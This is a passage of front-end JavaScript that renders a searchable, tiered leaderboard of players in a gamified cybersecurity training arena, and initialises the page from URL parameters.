      return `${d.getUTCFullYear()}-${String(d.getUTCMonth() + 1).padStart(2, '0')}-${String(d.getUTCDate()).padStart(2, '0')} ${String(d.getUTCHours()).padStart(2, '0')}:${String(d.getUTCMinutes()).padStart(2, '0')} UTC`;
    };

    const buildCard = (e, idx, isGm) => {
      const isFounder = Boolean(e.pinnedFounder);
      const totalQ = Number(e.totalQuests || totalArenaQuests || 200);
      const solvedArr = Array.isArray(e.solvedQuests) ? e.solvedQuests : [];
      const topIds = solvedArr.slice(0, 6).map((s) => s.id).join(', ');
      const skillsArr = Array.isArray(e.skills) ? e.skills : [];
      const skillsStr = skillsArr.length ? skillsArr.join(', ') : 'Cyber Defense Fundamentals';
      const narrative = Number(e.solvedCount || 0) > 0
        ? `${e.callsign} earned ${Number(e.xp || 0).toLocaleString()} XP across ${e.solvedCount}/${totalQ} verified challenges${topIds ? ` (${topIds}${Number(e.solvedCount || 0) > 6 ? ` +${Math.max(0, Number(e.solvedCount || 0) - 6)} more` : ''})` : ''} — mastering: ${skillsStr}.`
        : `${e.callsign} entered the ${totalQ}-Quest Real-Time Training Arena (${e.rankTitle}) and started climbing the cybersecurity career ladder.`;
      const sUtc = fmtPubUtc(e.startedAt);
      const cUtc = fmtPubUtc(e.completedAt);
      const timeBits = [`⏱ Time Spent: ${e.timeSpentLabel || 'Active Session'}`, sUtc ? `Started: ${sUtc}` : '', cUtc ? `Completed: ${cUtc}` : ''].filter(Boolean).join(' • ');

      const drawer = SEC.el('div', { className: 'wof-quests-drawer is-hidden' });
      if (solvedArr.length) {
        solvedArr.slice(0, 24).forEach((sq) => {
          drawer.appendChild(SEC.el('div', { className: 'wof-quest-row' }, [
            SEC.el('strong', { text: `✓ ${sq.id} (${sq.title || sq.id}) +${sq.xp || 100} XP` }),
            SEC.el('div', { text: `Skill: ${sq.domain || 'Cyber Defense'}${sq.lesson ? ` — ${sq.lesson}` : ''}` })
          ]));
        });
      } else {
        drawer.appendChild(SEC.el('div', { className: 'wof-quest-row', text: 'No finished missions recorded yet.' }));
      }

      const inspectBtn = SEC.el('button', {
        type: 'button',
        className: 'hud-btn hud-btn--ghost hud-btn--sm',
        text: `Finished Quests (${Number(e.solvedCount || solvedArr.length)}) ▾`,
        onClick: () => {
          const h = drawer.classList.toggle('is-hidden');
          inspectBtn.textContent = h ? `Finished Quests (${Number(e.solvedCount || solvedArr.length)}) ▾` : 'Hide Quests ▴';
        }
      });

      const cls = `wof-card${isGm ? ' wof-card--grandmaster' : ''}${e.featured ? ' wof-card--featured' : ''}${isFounder ? ' wof-card--founder' : ''}`;
      return SEC.el('article', { className: cls }, [
        SEC.el('div', { className: 'wof-card__head' }, [
          SEC.el('div', { className: 'wof-card__identity' }, [
            SEC.el('span', { className: 'wof-card__name', text: `${isFounder ? '👑 ' : (isGm ? '🏆 ' : '')}#${idx + 1} ${e.callsign}${e.featured && !isFounder ? ' ★' : ''}` }),
            ...(isFounder ? [SEC.el('span', { className: 'wof-card__founder-tag', text: Number(e.founderPriority) >= 2 ? '👑 PERMANENT #1 APEX FOUNDER • UNDEFEATED' : '👑 PERMANENT #2 OFFICIAL COLLECTIVE • UNDEFEATED' })] : []),
            ...(e.roleTitle ? [SEC.el('span', { className: 'wof-card__role', text: e.roleTitle })] : []),
            SEC.el('span', { className: 'wof-card__node', text: `🔒 IP Privacy Protected • ${e.location || 'Global Defender Node'}` })
          ]),
          SEC.el('span', { className: 'wof-card__rank-badge', text: `${Number(e.xp || 0).toLocaleString()} XP` })
        ]),
        SEC.el('div', { className: 'wof-card__time', text: timeBits }),
        ...(e.bio ? [SEC.el('p', { className: 'wof-card__bio', text: `"${e.bio}"` })] : []),
        SEC.el('p', { className: 'wof-card__narrative', text: narrative }),
        ...(skillsArr.length
          ? [SEC.el('div', { className: 'wof-card__skills' }, skillsArr.slice(0, 6).map((sk) => SEC.el('span', { className: 'wof-card__pill', text: `✓ ${sk}` })))]
          : []),
        SEC.el('div', { className: 'wof-card__foot' }, [
          SEC.el('span', { text: `${e.rankTitle} • ${e.solvedCount}/${totalQ} Solved` }),
          ...(e.socialUrl && /^https:\/\//i.test(e.socialUrl)
            ? [SEC.el('a', { className: 'wof-card__link', href: e.socialUrl, target: '_blank', rel: 'noopener noreferrer', text: 'Profile ↗' })]
            : []),
          inspectBtn
        ]),
        drawer
      ]);
    };

    mounts.forEach((mount) => {
      mount.textContent = '';
      let pubCat = 'all';
      let pubSort = 'score-desc';
      const getPubTier = (e) => {
        const totalQ = Number(e.totalQuests || totalArenaQuests || 200);
        if (e.pinnedFounder || e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= totalQ || Number(e.rank || 0) >= 9) return 'gm';
        if (Number(e.rank || 0) >= 4) return 'elite';
        return 'rising';
      };
      const sortPub = (arr) => arr.slice().sort((a, b) => {
        const fpDiff = Number(b.founderPriority || 0) - Number(a.founderPriority || 0);
        if (fpDiff !== 0) return fpDiff;
        const xa = Number(a.xp || 0); const xb = Number(b.xp || 0);
        const sa = Number(a.solvedCount || 0); const sb = Number(b.solvedCount || 0);
        const ra = Number(a.rank || 0); const rb = Number(b.rank || 0);
        if (pubSort === 'score-asc') return (xa - xb) || (sa - sb) || (ra - rb);
        if (pubSort === 'solved-desc') return (sb - sa) || (xb - xa) || (rb - ra);
        if (pubSort === 'rank-desc') return (rb - ra) || (xb - xa) || (sb - sa);
        return (xb - xa) || (sb - sa) || (rb - ra);
      });

      const searchIn = SEC.el('input', {
        type: 'search',
        className: 'wof-search',
        placeholder: 'Search challenger, skill, quest...'
      });
      const sortSel = SEC.el('select', {
        className: 'wof-sort-select',
        'aria-label': 'Sort Wall of Fame by score',
        onChange: (e) => { pubSort = e.target.value; renderFiltered(searchIn.value); }
      }, [
        SEC.el('option', { value: 'score-desc', text: 'Score: High → Low (XP)' }),
        SEC.el('option', { value: 'solved-desc', text: 'Most Quests Solved' }),
        SEC.el('option', { value: 'rank-desc', text: 'Rank: High → Low' }),
        SEC.el('option', { value: 'score-asc', text: 'Score: Low → High (XP)' })
      ]);

      const pubCatKeys = ['all', 'gm', 'elite', 'rising'];
      const pubCatBtns = [
        ['all', `ALL TIERS (${allEntries.length})`],
        ['gm', `🏆 GRANDMASTERS (${grandmasters.length})`],
        ['elite', `🔥 ELITE R4-8 (${allEntries.filter((e) => getPubTier(e) === 'elite').length})`],
        ['rising', `⚡ RISING R0-3 (${allEntries.filter((e) => getPubTier(e) === 'rising').length})`]
      ].map(([ck, lbl]) => SEC.el('button', {
        type: 'button',
        className: `wof-cat-pill${ck === 'all' ? ' is-active' : ''}`,
        text: lbl,
        onClick: () => {
          pubCat = ck;
          pubCatBtns.forEach((b, i) => b.classList.toggle('is-active', pubCatKeys[i] === ck));
          renderFiltered(searchIn.value);
        }
      }));

      const sectionsSlot = SEC.el('div', { className: 'wof-mount' });

      const renderFiltered = (qRaw) => {
        const q = String(qRaw || '').trim().toLowerCase();
        const matchFn = (e) => {
          if (pubCat !== 'all' && getPubTier(e) !== pubCat) return false;
          if (!q) return true;
          const hay = [e.callsign, e.roleTitle || '', e.bio || '', e.location, e.rankTitle, ...(e.skills || []), ...((e.solvedQuests || []).map((s) => `${s.id} ${s.title}`))].join(' ').toLowerCase();
          return hay.includes(q);
        };
        const sortedAll = sortPub(allEntries).filter(matchFn);
        const dirTag = pubSort === 'score-asc' ? 'SORTED: LOW → HIGH SCORE' : 'SORTED: HIGH → LOW SCORE';
        sectionsSlot.textContent = '';

        const tierGroups = [
          { key: 'gm', title: `👑 TIER 1 // APEX FOUNDERS & CISO GRANDMASTERS (${totalArenaQuests}/${totalArenaQuests} • ${totalArenaXp.toLocaleString()} XP)`, headCls: 'wof-cat-head wof-cat-head--gm', alwaysShow: pubCat === 'all' || pubCat === 'gm' },
          { key: 'elite', title: '🔥 TIER 2 // ELITE & HARD SPECIALISTS (RANK 4–8)', headCls: 'wof-cat-head wof-cat-head--elite', alwaysShow: pubCat === 'elite' },
          { key: 'rising', title: '⚡ TIER 3 // RISING & LOW-RANK CHALLENGERS (RANK 0–3)', headCls: 'wof-cat-head', alwaysShow: pubCat === 'rising' }
        ];

        let globalRank = 0;
        let renderedAny = false;
        tierGroups.forEach((grp) => {
          const bucket = sortedAll.filter((e) => getPubTier(e) === grp.key);
          if (!bucket.length && !grp.alwaysShow) return;
          renderedAny = true;
          const groupBox = SEC.el('div', { className: 'wof-cat-group' }, [
            SEC.el('div', { className: grp.headCls }, [
              SEC.el('span', { text: `${grp.title} (${bucket.length})` }),
              SEC.el('span', { text: dirTag })
            ])
          ]);
          if (bucket.length) {
            groupBox.appendChild(SEC.el('div', { className: 'wof-grid' }, bucket.slice(0, 18).map((e) => {
              const card = buildCard(e, globalRank, grp.key === 'gm');
              globalRank += 1;
              return card;
            })));
          } else if (grp.key === 'gm') {
            groupBox.appendChild(SEC.el('div', { className: 'wof-empty' }, [
              SEC.el('strong', { text: '🏆 The #1 Verified CISO Grandmaster Throne Is Open — Claim Your Spot!' }),
              SEC.el('p', { text: 'Complete all 150 real-world defensive cybersecurity challenges inside TerminalDeck to unlock official submission of your Name/Callsign, Role, Biography & Skills Obtained right here (zero real IP leaked).' }),
              SEC.el('div', { className: 'hud-btn-row' }, [
                SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--primary hud-btn--sm', text: 'Launch 150-Quest Arena & Start Climbing →', onClick: () => openCommandDeck() })
              ])
            ]));
          } else {
            groupBox.appendChild(SEC.el('div', { className: 'wof-empty' }, [
              SEC.el('strong', { text: 'No challengers in this tier match your filter yet.' }),
              SEC.el('p', { text: 'Climb ranks inside TerminalDeck to appear live in this verified category!' })
            ]));
          }
          sectionsSlot.appendChild(groupBox);
        });

        if (!renderedAny) {
          sectionsSlot.appendChild(SEC.el('div', { className: 'wof-empty' }, [
            SEC.el('strong', { text: 'Live Challenger Telemetry Ready' }),
            SEC.el('p', { text: 'Open TerminalDeck, set your Operator Callsign in "MY PROFILE & FINISHED", solve your first quest ("hop 1"), and watch your verified rank appear live here!' })
          ]));
        }
      };

      searchIn.addEventListener('input', () => renderFiltered(searchIn.value));
      mount.appendChild(SEC.el('div', { className: 'wof-toolbar' }, [
        SEC.el('div', { className: 'wof-cat-pills' }, pubCatBtns),
        SEC.el('div', { className: 'wof-toolbar__actions' }, [
          sortSel,
          searchIn,
          SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--ghost hud-btn--sm', text: '↻', title: 'Refresh Live Bulletin', onClick: () => hydratePublicWallOfFame() }),
          SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--primary hud-btn--sm', text: '👤 Submit / Track Profile', onClick: () => openCommandDeck() })
        ])
      ]));
      mount.appendChild(sectionsSlot);
      renderFiltered('');
    });
  }

  document.addEventListener('DOMContentLoaded', () => {
    bindShellControls();
    startTelemetryClock();
    initPrivacyConsent();
    hydratePublicWallOfFame();
    try {
      const qs = new URLSearchParams(global.location.search || '');
      const openParam = String(qs.get('open') || '').toLowerCase();
      if (openParam === 'cyberdeck' || openParam === 'terminal' || qs.get('cyberdeck') === '1') {
        const tabParam = String(qs.get('tab') || 'shell').toLowerCase();
        const allowedTabs = new Set(['sysmon', 'shell', 'vdisplay', 'files', 'programs', 'network', 'satellites', 'threats', 'scan', 'settings']);
        const safeTab = allowedTabs.has(tabParam) ? tabParam : 'shell';
        setTimeout(() => {
          openCommandDeck({ autoOpenTab: safeTab, autoAuth: qs.get('auth') === '1' });
        }, 120);
      } else if (qs.get('reset') !== '1' && qs.get('shareloc') !== '1' && qs.get('nav') !== '1' && global.localStorage) {
        const savedV = JSON.parse(global.localStorage.getItem('fs_vdisplay_state_v1') || 'null');
        if (savedV && savedV.open && (savedV.visitorActive || isWorldViewerAuthorized())) {
          setTimeout(() => {
            openCommandDeck({ autoRestoreVDisplay: true });
          }, 80);
        }
      }
    } catch (_e) { /* ignore */ }
  });

  global.FS_HUD = Object.freeze({
    openCommandDeck,
    openSecurityMonitor,
    openOverlay,
    closeOverlay,
    showToast,
    playHudBeep,
    playHudSfx,
    getTerminalRole,
    isTerminalAuthorized,
    isFullWorldAuthorized,
    isWorldViewerAuthorized
  });
})(window);
